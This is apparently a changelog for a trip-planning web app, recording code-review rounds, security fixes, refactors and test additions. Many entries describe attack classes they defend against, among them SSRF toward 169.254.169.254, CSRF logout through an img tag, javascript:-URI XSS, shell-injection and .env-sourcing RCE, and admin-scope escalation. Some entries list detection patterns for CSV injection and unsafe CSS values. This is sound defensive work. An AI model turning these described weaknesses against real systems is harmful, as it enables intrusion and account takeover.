  (lib leaf-ness / 3 hook 單一職責 / OceanMap compose shell / hook call 順序 /
   backward-compat re-export)
- `lib-no-reverse-import.test.ts` 仍綠 — mapTypes 拆掉解 lib→hooks reverse
- 既有 4 個 OceanMap test 全綠 (33 pass)
- 2 個 source-grep test 路徑更新 (v2_31_93 / v2_31_87)

closes #130 + 完整收尾 #124 (Round 6c)。

**Stats**: 2403 / 2403 全綠 (+9 從 2394). tsc clean.

## [2.33.56] - 2026-05-24

**Round 6c style token drift fix (backlog #124 partial)**

audit Round 6c "style helper" finding 時實際發現的是 27+ 個寫死的
stale Flat UI 紅 `#c0392b` fallback，跟現在 terracotta token
`#C13515` 不一致。strip 所有 fallback（非 update value）+ 立 guard test。

**VISUAL (token drift)**

10 個 component / page 全部 `var(--color-priority-high-dot, #c0392b)` 改
`var(--color-priority-high-dot)`：

- `src/components/shared/AlertPanel.tsx` (5)
- `src/components/shared/ConflictModal.tsx` (3)
- `src/components/shared/ConfirmModal.tsx` (7)
- `src/components/trip/TravelPill.tsx` (5)
- `src/components/trip/CustomPoiForm.tsx` (destructive, 1)
- `src/components/trip/TimelineRail.tsx` (inline style, 2)
- `src/pages/NewTripPage.tsx` (1)
- `src/pages/AddStopPage.tsx` (destructive, 2)
- `src/pages/AccountPage.tsx` (6)
- `src/pages/EntryActionPage.tsx` (3)

CSS variable 在 2026 全 browser universal，token 未定義 = UI 整體已壞，
fallback 救不了反而長期 drift。strip 後若 token miss 直接 inherit /
transparent，視覺上更容易 spot 問題。

**TESTING**

- `tests/unit/no-stale-terracotta-fallback.test.ts` — walk src/+css/ grep
  `#c0392b` / `rgba(192, 57, 43, ...)`。未來偷渡舊 fallback 回來都 fail。
  + 驗證 `css/tokens.css` 仍含 canonical token (對齊 DESIGN.md)。
- `npm test` 全綠 2394 / 2394 (+2)。

#124 部分完成；OceanMap 拆分仍待 mockup 決策。

doc: docs/code-review/round-6c-style-token-drift.md

## [2.33.55] - 2026-05-24

**Round 5d residuals — atomic write fixes (backlog #122)**

Round 5c defer 提到 4 個 backend residual。其中 oauth/reset-password +
oauth/send-verification rate limit 已於 v2.33.52 (round 8d) 補。本 PR
處理剩餘 3 個 atomic write 議題 + 1 個政策註解。

**SECURITY (HIGH)**

- `account/connected-apps/[client_id].ts` — revoke 改 `db.batch([
  deleteConsent, deleteTokens])` 原子執行。之前 `consentAdapter.destroy()` +
  DELETE tokens 分兩步，第二步失敗 → consent 已刪但 token 仍有效，撤銷後
  app 仍能呼叫 API（security 缺口）。

**RELIABILITY (HIGH)**

- `trips/[id]/days/[num]/entries.ts` (POST) — `syncEntryMaster` 失敗 →
  compensating `DELETE FROM trip_entries WHERE id = ?` + rethrow
  `SYS_DB_ERROR`。之前 entry 存在但無 master，後續 addAlternate 觸發
  MISSING_MASTER 直到下次 GET self-heal。
- `trips/[id]/entries/[eid]/copy.ts` — trip_entry_pois batch 失敗 →
  compensating DELETE 補救。D1 無 BEGIN/COMMIT，best-effort 是現有 platform
  能做到的最好方案。

**DOCS**

- `oauth/authorize.ts` `prompt=consent` 政策註解：既有 tokens 保持有效
  直到 TTL 或 user 手動 revoke；consent.ts upsert overwrites；對應 OAuth
  2.0 spec — prompt=consent 只強制 UI re-prompt，不 invalidate
  authorization 狀態。

**TESTING**

- `tests/unit/round-5d-residuals.test.ts` — 11 個 source-grep test。
- `npm test` 全綠 2392 / 2392 (+11)。

closes backlog #122。剩餘: #124 (OceanMap 拆分 — 需 mockup 決策)。

doc: docs/code-review/round-5d-residuals.md

## [2.33.54] - 2026-05-24

**Round 10 — src/lib runtime reverse imports rip-out (backlog #117)**

`src/lib/` 是架構 leaf 層 — 不允許 import hooks / components / pages。
拆掉 2 個違規 import 並立 architectural guard test 鎖住未來。

**REFACTOR**

- `src/lib/networkBus.ts` 新增 — pub/sub registry 從 `useOnlineStatus.ts`
  搬下 leaf 層。`apiClient.ts` 改 `import './networkBus'`（原本反向 import
  `'../hooks/useOnlineStatus'`）。
- `src/lib/toastBus.ts` 新增 — state machine + helpers 從
  `components/shared/Toast.tsx` 搬下 leaf 層（17 個 caller backward
  compat 經 component re-export）。`tripExport.ts` 改 `import './toastBus'`
  （原本反向 import `'../components/shared/Toast'`）。
- `src/hooks/useOnlineStatus.ts` / `src/components/shared/Toast.tsx`
  改成 thin re-export shell，純 React 邏輯保留。

**TESTING**

- `tests/unit/lib-no-reverse-import.test.ts` — walk `src/lib/` 全部 .ts，
  對 9 個 forbidden prefix 做 grep guard。未來任何反向 import 都會 fail。
- 2381 / 2381 全綠 (+1 從 2380)。

closes backlog #117。剩餘 backlog：#122 (oauth/authorize + entries
batch)、#124 (OceanMap 拆分)。

## [2.33.53] - 2026-05-24

**Round 9 — src/lib zero-test catch-up (backlog #116)**

`src/lib/` 5 個無覆蓋率模組補測試。tripExport.ts 用 source-grep
鎖死 v2.33.36 security audit round 1 mitigation（path traversal +
CSV injection），其餘走 behavioural test。

**TESTING**

- `tests/unit/dayArtMapping.test.ts` — 9 個 test
  (extractArtKeys 優先序 / dedup / limit / 中日英 keyword)
- `tests/unit/mapRow.test.ts` — 9 個 test
  (snakeToCamel + mapRow + mapRows + JSON_FIELDS 為空 array contract)
- `tests/unit/constants.test.ts` — 16 個 test
  (SAFE_COLOR_RE 接受 hex/rgb/var/named + 拒絕 javascript:/expression()/url() +
   safeColor fallback + TRIP_TIMEZONE 4 個目的地 + getLocalToday YYYY-MM-DD)
- `tests/unit/docKeys.test.ts` — 4 個 test
  (5 個 doc type + UI tab order + 與 backend `[type].ts` VALID_TYPES 對齊)
- `tests/unit/tripExport.test.ts` — 14 個 test (source-grep)
  (safeFileBase strip 控制字元 + 80 char limit + csvSafe 偵測 =+-@\\t\\r +
   單引號 prefix + console.error log + showToast user feedback + CSV BOM +
   17-column schema + 4 format dispatch)

未測：`src/lib/sentry.ts` — 純初始化 side effect (init() in PROD only)，無
testable surface 而 skip。

**剩餘 backlog**: #117 src/lib runtime reverse imports（需 scan import
graph），#122 oauth/authorize + entries batch，#124 OceanMap 拆分。

## [2.33.52] - 2026-05-24

**Round 8d — cleanup backlog sweep**

收尾 round 5d / 6c / 8d defer list 中可獨立完成的 5 個 finding，
不需要 mockup / refactor 的低風險修正一次性 ship。doc:
`docs/code-review/round-8d-cleanup-backlog.md`。

**SECURITY (HIGH)**

- `functions/api/oauth/reset-password.ts` — 加 per-IP rate limit
  (LOGIN policy 5/15min + 30min lockout)。原本 endpoint 沒套
  rate limit，attacker 可暴力嘗試 reset token。429
  `RESET_RATE_LIMITED` + `Retry-After` header。
- `functions/api/oauth/send-verification.ts` — 加 per-IP + per-email
  rate limit (FORGOT_PASSWORD 3/h + 1h lockout)。原本可被當 email
  spam relay + timing-based user enumeration。anti-enumeration：
  per-IP / per-email 兩個 key message 完全統一不洩漏 email 是否存在。
- `scripts/daily-report.js` — SSRF defense 加 ALLOWED_HOSTS allowlist。
  原本只 filter `/^https?:\/\//`，attacker 控的 `trip_requests.message`
  含 `http://169.254.169.254/...` internal URL 也會被 probe（mac mini
  在 funnel network 能 reach 內網）。新 `isAllowedUrl()` parse URL +
  protocol guard + 8 個合法 maps host exact match。

**RELIABILITY (HIGH)**

- `src/components/trip/TripMapRail.tsx` — scroll-spy race fix。
  原本 `useEffect` 一次性 `querySelectorAll('[data-day]')`，TripPage
  async fetch trip + days 期間 `<DayCard>` 還沒 mount → observer
  看不到任何 target → scroll-spy 永遠不 trigger。新 MutationObserver
  fallback + WeakSet 去重：初次找不到時掛 body subtree watcher，
  detect 到第一批 section mount → attach IntersectionObserver →
  disconnect mutation observer。cleanup `disconnect` 兩個。
- `scripts/com.tripline.api-server.plist` — launchd hardening。
  `KeepAlive=<true/>` 改 dict `<SuccessfulExit><false/></...>`
  (exit 0 不 respawn，例如 self-destruct empty queue 路徑) +
  `ThrottleInterval=10` (防 panic loop hot-spin) +
  `EnvironmentVariables.PATH` 前綴 `/opt/homebrew/bin` (tmux
  discovery on Apple Silicon)。

**TESTING**

- `tests/unit/cleanup-backlog.test.ts` — 12 個 source-grep test。
- `npm test` 全綠 2328 / 2328。

**剩餘 defer**（留原 task，需要 plan-eng-review）

- Round 5d: oauth/authorize prompt=consent + entries POST/copy batch transaction
- Round 6c: OceanMap internals 拆分 + style helper 抽取
- Round 8d: scripts/api-server.ts polish + scripts/logs/ rotation

## [2.33.51] - 2026-05-24

**scripts/ round 8c — final polish (closes Round 8)**

最後一個 module 整體 review 收尾。doc: `docs/code-review/round-8c-scripts-polish.md`。

**HIGH**

- `mac-mini-cron-patch/apply-patch.sh:167` — 拔 `set -a; source "$ENV_PATH"`
  (`.env` 含 `$(...)` 即 RCE)。改用 node helper parse + key shell-safe
  regex + 0600 mode stat check before parse。
- `tripline-api-server.ts:22-31` — inline `.env` parser drift from
  `lib/load-env.js`。改 quote strip 雙+單 + key validate 對齊 sister scripts。

**MEDIUM**

- `dump-d1.js`: backup dir 含 PII → mkdir mode 0o700 + 個別 JSON 0o600。
- `daily-check.js:246`: npm audit execSync 加 `maxBuffer: 32MB` (拔 ENOBUFS on
  heavy deps output)。
- `google-poi-refresh-30d.ts:67`: `firstCall = false` 搬進 `finally` block —
  之前 success path 才設，第一個 POI 拋 non-401 後第二個 401 即誤觸
  "first-call 401" Telegram alert。

**Tests (+10)**

- `tests/unit/round8c-scripts-polish.test.ts` — 5 fix area source-grep guard。

2316/2316 unit pass。

**Round 8 closure**

| Round | PR | Fixes | Tests |
|---|---|---|---|
| 8a | #728 | 1 CRITICAL + 5 HIGH + 1 MED | +25 |
| 8b | #729 | 2 HIGH + 4 MED | +11 |
| 8c | #730 (this) | 2 HIGH + 3 MED | +10 |
| **Total** | | **1 CRITICAL + 9 HIGH + 8 MED** | **+46** |

scripts/ 38 檔 / 4.5k LOC review complete。剩 LOW + 部分 MED 在
`round-8a/b/c` docs 列為 backlog。

**整個 repo review sweep 完成** — 6 modules × 多輪 PRs：
- lib (rounds 1-3) / hooks (4-4.5) / api (5a-5c) / components (6a-6b) /
  pages (7a-7c) / scripts (8a-8c)
- 累計 17 PRs (#715-#730) + 8 個 review docs in `docs/code-review/`

## [2.33.50] - 2026-05-24

**scripts/ round 8b — HIGH residuals + MED polish**

延續 v2.33.49 round 8a，處理 round 8a 留下的最高優先 HIGH residuals + 4 個
MED。完整 doc: `docs/code-review/round-8b-scripts-residuals.md`。

**HIGH**

- `provision-admin-cli-client.js` `--rotate-secret` 預設 cascade revoke
  `oauth_access_tokens` + `oauth_refresh_tokens`，新 `--keep-tokens` opt-out
  flag for graceful rollover。之前 1h grace window 不可接受 (incident response)。
- `daily-report.js` `/api/trips` + `/api/trips/:id/days` 加 OAuth Bearer
  auth via `lib/get-tripline-token` — post v2.33.41 anonymous-read fix 後
  daily-report 已 silent green (讀不到 unpublished trip 但無 error surface)。
  Token mint 失敗 graceful skip checkLinks (不 crash 整 report)。

**MEDIUM**

- `_lib/cron-shared.ts::alertTelegram` env missing → `console.warn` once
  (拔 silent no-op 故障模式) + TOKEN format validate (同 send-telegram.sh
  v2.33.49)。
- `lib/d1-client.js`:
  - 1 retry on 5xx + 500ms backoff (D1 capacity hiccup recovery)
  - error stringify 改 `'unknown'` fallback (拔 json body SQL params leak)

**Tests (+11)**

- `tests/unit/round8b-scripts-residuals.test.ts` — source-grep wiring guard
  for 4 fix area (provision cascade / daily-report auth / cron-shared warn /
  d1-client retry + safer error)

2306/2306 unit pass。

**Round 8c follow-up (doc 列)**

- HIGH 留 3 個: execSync SQL refactor 5 callsite / init-local-db / apply-patch source RCE
- MED 留 14 個 (api-server polish / log rotation / daily-* misc / launchd plist hardening / etc)
- LOW 留 11 個

## [2.33.49] - 2026-05-24

**scripts/ review round 8a — CRITICAL + HIGH security + critical test gap**

3-agent review on `scripts/` 38 files / ~4,552 LOC（最後一個 module）。本
PR 撿 1 CRITICAL + 5 HIGH security + 1 MED security + 25 critical test。完整
finding (含 5 HIGH + 16 MED + 11 LOW + test gap 留 round 8b/8c) doc:
`docs/code-review/round-8a-scripts-security.md`。

**CRITICAL**

- `tripline-api-server.ts:88` — `sessionPrefixForSkill` 只 lowercase + 拔 `/`，
  無嚴格驗證 → 未來 PR 把 skill 暴露給 HTTP query 即 shell command injection。
  加 `ALLOWED_SKILLS` Set + `assertAllowedSkill()` 3 個 entry-point gate
  (sessionPrefixForSkill / spawnTmuxRequest / processLoop)。

**HIGH**

- `tripline-job.sh:22` — `.env.local` parser 不 strip 外層 quote → 含 quote
  的 secret 被原樣 export → curl 401。加雙/單 quote strip + key shell-safe
  regex validate。
- `tripline-job.sh:99` — API server unreachable 時 `exit 0` mask outage。改
  `exit 1` 讓 launchd 看到 error。
- `lib/get-tripline-token.js:41` — Legacy regex parser 跟 sister script drift
  silent fail。改 shared `loadEnvLocal()` from `./load-env`。
- `_lib/cron-shared.ts:35` — 同樣 drift (只 strip 雙引號)。雙/單 quote 都
  strip + key validate。
- `smoke/poi-favorites-rename-post-deploy.sh:14` — `set -uo pipefail` 缺
  `-e`，prod D1 INSERT 後 partial failure 不 abort → leak orphan rows。
  改 `set -euo pipefail`。

**MEDIUM security**

- `lib/send-telegram.sh:32` — `${TOKEN}` unquoted interpolate into curl URL，
  攻擊者寫 `.env.local` 可 inject query string redirect。加 TOKEN regex
  `^[0-9]+:[A-Za-z0-9_-]+$` + CHAT_ID numeric-only validate。

**Tests (+25)**

- `d1-client-script.test.ts` (+14) — test-engineer **CRITICAL gap**：
  scripts/lib/d1-client.js 5 個 callers 共用但**零測試**。守 SELECT path /
  INSERT path / failure path / auth header / URL composition。
- `round8a-scripts-security.test.ts` (+11) — source-grep wiring guard 6 個 fix

2295/2295 unit pass (+25)。

**Round 8b/8c follow-up (見 round-8a doc)**

- 5 HIGH 留下 round: provision-admin-cli `--rotate-secret` cascade revoke /
  daily-report `/api/trips` 加 auth / execSync SQL refactor (5 callsite) /
  init-local-db string-built SQL / apply-patch.sh source `.env` RCE
- 16 MED + 11 LOW 列在 doc

## [2.33.48] - 2026-05-24

**src/pages/ review round 7c — critical test gap fill**

關 round 7 三輪 sweep：補 round 7a/7b test-engineer audit 點出的最 critical
test gap。完整 doc: `docs/code-review/round-7c-pages-tests.md`。

**Tests added (+22)**

- `new-trip-page-smoke.test.tsx` (+13) — NewTripPage 932 LOC 原本**零測試**
  (onboarding 主流程 CRITICAL gap)。本檔 source-grep + wiring smoke：auth
  gate / 7 個 testid / POST `/trips` / TripDatePicker / dnd-kit Sortable /
  usePoiSearch / v2.31.36 migration 0068 regression guard (`default_travel_mode`
  / `self_drive_*` 不該再寫)。
- `trip-page-focus-id.test.tsx` (+9) — v2.31.93 just shipped `?focus=<entryId>`
  deep-link flow，page-level wiring 之前無 regression test。本檔守 searchParam
  read / `data-scroll-anchor` selector / `CSS.escape` / scrollIntoView /
  early return / requestAnimationFrame wrap / `?sheet=collab` legacy redirect
  / v2.33.46 round 7a setTimeout cleanup regression。

**Skipped (with rationale)**

- EditTripPage `defaultTravelMode` camelCase regression — 該欄位 migration
  0068 已 DROP，risk = 0
- ChatPage SSE/polling integration — 需 mock 整個 useRequestSSE state machine，
  e2e 較適合
- AddPoiFavoriteToTripPage full flow — 575 LOC 多 hook，獨立 spec
- TripPage TripSegmentsContext — 已有 dedicated hook test

**Round 7 closure**

- 7a: 3 HIGH security + 2 HIGH effect bug + 3 MED security
- 7b: 3 HIGH effect bug + 1 MED + 3 LOW
- 7c: 22 case regression test + NewTripPage smoke

src/pages 33 files / 20.1k LOC review 完成。剩 13 MED + 7 LOW + 4 test gap
列在 round-7b doc 7c section，下批次處理。

2270/2270 unit pass (+22)。

## [2.33.47] - 2026-05-24

**src/pages/ review round 7b — HIGH effect bugs + selective MED + LOW**

延續 v2.33.46 round 7a，處理 round 1 留下 3 個 HIGH effect bug + 1 個 MED +
3 個 LOW。完整 finding doc 在 `docs/code-review/round-7b-pages-effect-bugs.md`。

**HIGH effect bug**

- `ChatPage.tsx:601` — `useEffect([])` 內讀 `activeTripId` stale closure
  (strict-mode double-mount 第二 pass 抓 initial value clobber persisted
  ActiveTripContext)。改 `activeTripIdRef` sync + 讀 ref.current。
- `EditEntryPage.tsx:1131` — Global `keydown` listener `⌘+Enter/⌘+S/Esc`
  沒 check inner modal 開著 → Esc-trap conflict (Escape 同時 fire 內外 modal
  cancel)。加 `showDiscardModal || altSwapConfirm` guard + skip TEXTAREA/
  INPUT for Escape + skip e.repeat。
- `AccountPage.tsx:188` — Logout 失敗 modal 卡死，success/fail 都不關 modal
  + raw error.message leak backend detail。改 success/fail 都 close modal +
  失敗顯 toast + `navigate('/login', {replace: true})` + ApiError 分支不
  leak detail。

**LOW**

- `ChatPage.tsx:836` — `buildMessagesWithDividers(messages)` 每 keystroke
  重 walk → `useMemo([messages])`。
- `LoginPage.tsx:230` — `failureCount` mount-effect read 改 lazy
  `useState(() => sessionStorage.getItem(...))` 避免 first-paint flash。
- `EmailVerifyPendingPage.tsx:99` — 1Hz interval 不停 fire on hidden tab
  → 加 `visibilitychange` listener pause/resume + catch-up tick。

**Tests**

- 既有 `account-page.test.tsx` navigate assertion 更新 `{ replace: true }`
- 2248/2248 unit pass

**Round 7c/7d follow-up**

完整 13 個 MED + 7 個 LOW + 5 個 critical test gap 列在
`docs/code-review/round-7b-pages-effect-bugs.md`。NewTripPage 932 LOC
zero coverage 最高優先。

## [2.33.46] - 2026-05-24

**src/pages/ review round 7a — HIGH security + critical effect bugs**

3-agent review on `src/pages/` 33 files / 20,110 LOC (最大模組)。本 PR 撿
HIGH security + 2 個 HIGH effect bug + 3 個 MED security。剩 16 個 MED + 10
個 LOW + 5 個 test gap 留 round 7b/7c (完整 finding doc 在
`docs/code-review/round-7a-pages-security.md`)。

**HIGH security (security-auditor flagged)**

- `SessionsPage.tsx:348` — Logout `<a href="/api/oauth/logout">` GET-trigger
  state change → 任何 forum/chat `<img src=...>` 即登出 victim (CSRF logout
  DoS)。改 POST button via `apiFetchRaw + navigate('/login', {replace})`
  對齊 AccountPage pattern。
- `EditEntryPage.tsx:1232` — `<a href={alt.reservationUrl}>` 無 scheme check
  + 只 `rel="noreferrer"` → co-editor 寫 `javascript:` URI 即 XSS-on-click
  + tabnabbing。加 `escUrl()` + `rel="noopener noreferrer"`。
- `ConsentPage.tsx:134` — `app_name = clientId` 直接反映 URL param → attacker
  構 `?client_id=Tripline%20Official%20Login` 騙 user click Allow。改顯
  「未知應用程式 (client_id=...)」+ 警告 description until backend
  `/api/oauth/client-info` 上線。

**HIGH effect bug (code-reviewer flagged)**

- `TripPage.tsx:529` — 300ms `setTimeout` 無 cleanup，rapid nav 後 fire
  `scrollIntoView` on stale DOM。加 `cancelAnimationFrame + clearTimeout`。
- `LoginPage.tsx:344` — Countdown timer 純 -1 counter，tab background
  throttling 後 absolute time 已過 counter 沒減 → user stuck in locked UI。
  改 `Date.now()` baseline via `lockedUntilRef`。

**MEDIUM security**

- `ConsentPage.tsx:121` — Scope render 加 `KNOWN_SCOPES` allowlist + 未知
  scope 顯「⚠ 未知範圍 — 請勿授權」+ cap 64 char。
- `ConsentPage.tsx:215` — `redirect_uri` 加 `isPlausibleRedirectUri()`
  client-side guard (https/http only)。
- `ChatPage.tsx:904` — `m.markdown` 限 `role === 'assistant'` 才走
  MarkdownText path (defense in depth — co-editor message 即使 column 誤
  標 markdown=1 也不 trust)。

**Tests (+11)**

- `round7a-security.test.tsx` — source-grep + behavior assertion，6 個
  describe block 對應 6 個 fix area。

**Round 7b/7c follow-up（doc 完整列出）**

3 個 HIGH (ChatPage stale closure / EditEntryPage keydown modal-aware /
AccountPage logout flow) + 14 個 MED + 10 個 LOW + 5 個 critical test gap
(NewTripPage 932 LOC zero coverage 最高優)。

2248/2248 unit pass。

## [2.33.45] - 2026-05-24

**src/components/ review round 6b — IMPORTANT + LOW + orphan cleanup + docs**

User 新規則「LOW finding 也要做 + 每次 review 留下文件」啟動。
全 round 1-6 review 報告回填到 `docs/code-review/`，本 round 起完整 finding 包
含 LOW 都進 doc + LOW 該做的都做。

**New: `docs/code-review/` review reports**

10 個 markdown 文件回填過去所有 round：
- README.md (index + 流程)
- round-1-lib-security.md ~ round-6b-components-low.md

每 doc 含：HIGH / MED / LOW finding triage + status (✅ fixed / 🔄 defer / ❌
won't fix + rationale)。

**Code fixes**

IMPORTANT:
- `TimelineRail` `StopPoiChoiceCard` 加 `memo` (之前 alternate POI 列表跟著
  RailRow 重 render — 10 alternates × 7 day trip 多餘 70 個 render)
- `AppShell` scroll listener cleanup reset `lastYRef = 0` (bottomNav 切換
  重 mount stale state)
- `HourlyWeather` `for-in` over Record → `Object.entries`（strict mode 安全）

LOW:
- `Icon.tsx` dangerouslySetInnerHTML 加 inline 註解警告 ICONS map 必須
  hardcoded (CSP-strict / future regression guard)
- `DesktopSidebar.tsx` user.name truncation 改 `Array.from(...).slice` —
  CJK / emoji surrogate pair 不在中間切 broken glyph
- `ThemeArt.tsx` 刪 3 個 dead export (`DayHeaderArt` / `DividerArt` / `NavArt`
  一直回 null)，留 `FooterArt` 唯一活的

Orphan cleanup (grep 確認 0 import):
- 刪 `trip/UndoToast.tsx` + test
- 刪 `trip/ConflictModal.tsx` (`shared/ConflictModal.tsx` 是 canonical) + test
- 刪 `trip/TripHealthBanner.tsx` + test

**Tests (+8, -12 deleted orphan tests)**

- `confirm-modal-a11y.test.tsx` — 8 case (open/close/auto-focus/Escape/backdrop/
  confirm click/busy disable/warning conditional/cleanup Escape after close)

2237/2237 unit pass (net -4 from deleted orphan tests, +8 new)。

**Won't fix from agent suggestions (留在 doc 內附 rationale)**

- CollabPanel tripIdRef indirection — 是 race-guard 正確 pattern 非 anti-pattern
- TimelineRail handleDragEnd stale state — 重新分析 flow 正確
- Style injection helper extraction (42 callers) — 大規模 refactor 獨立 PR
- OceanMap marker rebuild / Segment dep / TripMapRail scroll-spy race —
  巨型 component 內部 refactor 獨立 PR

## [2.33.44] - 2026-05-24

**src/components/ review round 1 — CRITICAL + HIGH security + 3 top test gap**

3-agent review on `src/components/` 63 檔 / 11.6k LOC（code reviewer +
security auditor + test engineer 平行）。本 PR 撿 CRITICAL + HIGH +
critical MED + top-3 test gap；剩 IMPORTANT 留 round 6b。

**CRITICAL fix**

- `TimelineRail.tsx:873` — `useMemo(() => setOrderOverride(null), [eventsKey])`
  side-effect masquerading as memo (React 19 concurrent / strict mode fires
  twice + warning) → 改正確的 `useEffect`。

**HIGH security fix**

- `StopLightbox.tsx:307` `<a href={currentPhoto.source}>` 套 `escUrl()` —
  之前無 scheme check，若 `pois.photos` JSON column 含 `javascript:` URI
  (insider write / future user-photo upload / 被入侵 enrichment pipeline)
  → XSS-on-click。

**MEDIUM security**

- `StopLightbox.tsx:269` `<img src>` 加 `escUrl()` + `referrerPolicy="no-referrer"`
  + `crossOrigin="anonymous"` — 避免 Referer 洩漏 trip URL 給 Google CDN，
  + 防 `data:` SVG / 任意 cross-origin host 追蹤像素。
- `mapDay.ts::parsePhotos` 加 `isSafePhotoUrl(u)` `https://` allowlist —
  defense in depth：任何未來 write path 寫進非 https URI 都在 parse 時被剝
  除（不仰賴每個 consumer 自己防）。
- `ErrorPlaceholder.tsx` 寫 `pendingErrorReports` localStorage 前 strip
  query string + fragment：`new URL(window.location.href).pathname` 才存。
  避免 share token / OAuth code 跨 session 持久化。
- `ErrorBoundary.tsx` `console.error` gate 在 `import.meta.env.DEV` — Sentry
  已捕，prod console 噴 stack 不增資訊且 leak filename / line 給 devtools。

**Quality**

- `HourlyWeather.tsx:64` ref write during render 搬進 `useEffect` (React
  anti-pattern，strict mode fires twice)。

**Tests (3 new files, +28 cases)**

- `tests/unit/markdown-text-xss.test.tsx` — 12 case 端到端 XSS pipeline
  (markdown → sanitize → DOM): script tag / on* attr / svg use / formaction /
  SPA path keep / protocol-relative reject / javascript: href reject / inline
  mode XSS guard / style strip / target=_blank rel injection。
- `tests/unit/infobox-safetext.test.ts` — 10 case `safeText()` shape
  adapter (null / string / number / boolean / `{label, text}` / `{text}` /
  `{name}` 優先順序 / 未知 shape fallback / array / mixed types)。
- `tests/unit/error-boundary.test.tsx` — 5 case (normal children / fallback
  UI / Sentry capture wire / custom fallback prop / retry counter 達 max
  隱藏 reload)。

2249/2249 unit pass (+28)。

**Round 6b 留 follow-up（IMPORTANT 較大手術）**

- `TimelineRail.tsx:875-916` `handleDragEnd` stale state bug
- `TimelineRail.tsx:764-839` inline-style confirm modal → 用 portal-mounted ConfirmModal
- `OceanMap.tsx:282` Segment polyline effect missing `dayNum` dep
- `OceanMap.tsx:464` Marker rebuild on every parent re-render
- `TripMapRail.tsx:97` scroll-spy IntersectionObserver 跟 DaySection mount 賽跑
- `Segment` from/to refs 新 → 拆 scalar props (defeats memo)
- `StopPoiChoiceCard` not memo
- `Toast.tsx` module singleton cross-test pollution
- `AppShell.tsx` `lastYRef` reset
- `TripDatePicker` nested popover outside-click 衝突
- Style injection helper extraction (42 callers）
- Orphan candidates: `trip/UndoToast.tsx` / `trip/ConflictModal.tsx`（與
  shared/ 重複）— 需 grep verify 全 codebase 後刪
- Test gaps: ConfirmModal / InputModal a11y / focusId rail-side regression

## [2.33.43] - 2026-05-24

**Security round 5c — backend residual HIGH/MED fixes**

延續 v2.33.41 + v2.33.42，本 PR 收尾 functions/api/ review 的最後一批
findings：

**Bearer CSRF defense in depth**

- `_middleware.ts::checkCsrf` Bearer 請求若帶 Origin header，仍 enforce
  `isAllowedOrigin(origin, env)`。之前 Bearer skip CSRF 完全，意味著 XSS
  從 evil.com 偷到 access_token 後直接從 evil.com server-side 發 mutating
  call 即可繞 Origin check。新邏輯：
  - Bearer + 無 Origin → skip（CLI / scheduler legitimate use case）
  - Bearer + Origin 在 allowlist → allow
  - Bearer + Origin 非 allowlist → 403 (XSS-stolen token reuse 擋下)

**SQL error swallow → constraint re-classification**

- `trips/[id]/entries/[eid].ts` PATCH catch:
  - `UNIQUE constraint` failure → `DATA_CONFLICT` (409) 而非 503
  - `FOREIGN KEY constraint` failure → `DATA_VALIDATION` (400)
  - 其他 → 仍 `SYS_DB_ERROR` (503)
- DELETE 同 pattern (FK 相依資料 → 409)。

**Atomic write — trip_entry_pois INSERT**

- `trips/[id]/entries/[eid]/trip-pois.ts` 把 `INSERT trip_entry_pois` +
  `UPDATE trip_entries.entry_pois_version` 收進同一 `db.batch([...])`。
  之前兩個分開 await，INSERT 成功 + UPDATE 失敗會留下「entry 新增 POI
  但 version 沒 bump」的 inconsistent state，破壞 OCC invariant。D1 batch
  整體 rollback 保 atomic。

**Tests**

- 新 `tests/api/round5c-security.test.ts` (+6 source-grep case): middleware
  Bearer + Origin gate、entries[eid] PATCH/DELETE UNIQUE/FK re-classify、
  trip-pois batch atomicity。
- 既有 middleware + entry-pois integration suite 83/83 過。2221/2221 unit pass。

**Round 5d 留 (small remaining)**

- `oauth/authorize.ts` `prompt=consent` 不 invalidate consent — 政策決定
  待議 (per-user max-scope cap vs step-up auth)
- `entries/[num]/entries.ts` POST + `entries/[eid]/copy.ts` 同樣 split write
  patterns 待 batch refactor (體積大，獨立 PR 較好)
- Misc MED/LOW: oauth/reset-password rate limit、oauth/send-verification
  rate limit、reports 文字 validate 一致性

## [2.33.42] - 2026-05-24

**Security round 5b — remaining HIGH/MED backend findings**

延續 v2.33.41 anonymous-read fix，本 PR 處理 `functions/api/` round 1
review 剩餘的 HIGH + MED security findings：

**user-enumeration oracles 全收尾**

- `permissions.ts POST` response shape 統一 (`'permission_added'` →
  `'invitation_sent'`，已註冊 + 未註冊兩 branch 走同 message)。之前任何
  logged-in user 可探測任意 email 是否已註冊。
- `oauth/login.ts` `LOGIN_RATE_LIMITED` 訊息 unify — 之前 IP-bucket 用
  「登入嘗試過多」，email-bucket 用「此 email 登入嘗試過多」，攻擊者燒
  5 個 attempt 觀察訊息差就知 email 是否存在。
- `oauth/forgot-password.ts` `FORGOT_PASSWORD_RATE_LIMITED` 同樣 unify
  message。

**Privilege escalation chain (dev/apps)**

- `dev/apps.ts::validateScopes` 改 allowlist (`openid` / `profile` /
  `email` / `offline_access`)，拒絕 `admin` / `companion` scope。之前
  user-self-service 可在 `allowed_scopes` 塞 `admin`，雖 status 初始
  `pending_review` 但 ops flip 為 active 而沒 scrub scope，attacker 拿
  `client_credentials` 即得 admin-token (透過 `_middleware.ts:371`
  `isAdmin = scopes.includes('admin')`)。

**SSE CORS leakage**

- `requests/[id]/events.ts` 拔掉 `Access-Control-Allow-Origin: *` —
  同 origin SPA 不需要，EventSource 跨 origin 不會送 cookie，這 header
  之前只是放鬆 attack surface。

**Public proxy paid quota DoS**

- 新 `RATE_LIMITS.ROUTE_PER_IP` / `POI_SEARCH_PER_IP` / `REPORTS_PER_IP`：
  - `/api/route` (Google Routes ~$5/1000): 100/24h per IP
  - `/api/poi-search` (Google Places Text Search ~$32/1000): 200/24h per IP
  - `/api/reports` (anonymous report write): 200/24h per IP
- Auth'd user 走 autocomplete 已有 1000/24h，本 PR 補匿名 endpoint 防線。

**reports.ts hardening**

- Field-length cap (`url` / `errorMessage` / `userAgent` / `context` 等
  全 clamp 到 2000 char + strip newline)。
- TripId 必須存在於 `trips` table — 之前任意字串可寫 D1 spam。

**Pagination bug**

- `requests.ts` `after` / `afterId` 分支從 `<` 改 `>` (符合 cursor semantic
  「比此 cursor 新」)。sort=asc 拿到的 page 之前是錯方向。

**Tests**

- `tests/api/round5b-security.integration.test.ts` — 7 case:
  - permissions response shape unified (registered vs unregistered same shape)
  - dev/apps validateScopes 拒 admin (source-grep)
  - reports nonexistent tripId → 404
  - reports field > 2000 char 被 clamp
  - SSE 不再帶 `Access-Control-Allow-Origin: *`
  - requests.ts after/afterId 用 `>` 比較
